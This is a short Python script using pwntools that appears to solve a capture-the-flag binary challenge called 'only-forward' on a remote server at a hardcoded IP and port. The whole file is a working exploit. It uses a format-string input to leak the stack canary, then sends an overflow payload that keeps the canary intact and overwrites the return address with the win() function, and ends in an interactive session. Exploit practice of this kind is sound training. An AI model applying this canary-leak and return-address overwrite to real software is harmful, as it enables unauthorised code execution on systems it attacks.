from pwn import *

elf = ELF('only-forward/chal')
context.binary = elf
p = remote('34.170.146.252', 26872)

win_addr = elf.symbols['win']
log.info(f"win() at {hex(win_addr)}")

p.recvuntil(b"What's your name?\n")
p.sendline(b"%23$p")

p.recvuntil(b"Hello!\n")
canary = int(p.recvline().strip(), 16)
log.info(f"Canary: {hex(canary)}")

p.recvuntil(b"Tell me something:\n")

payload  = b'A' * 72         
payload += p64(canary)
payload += b'B' * 8 
payload += p64(win_addr)

p.sendline(payload)
p.interactive()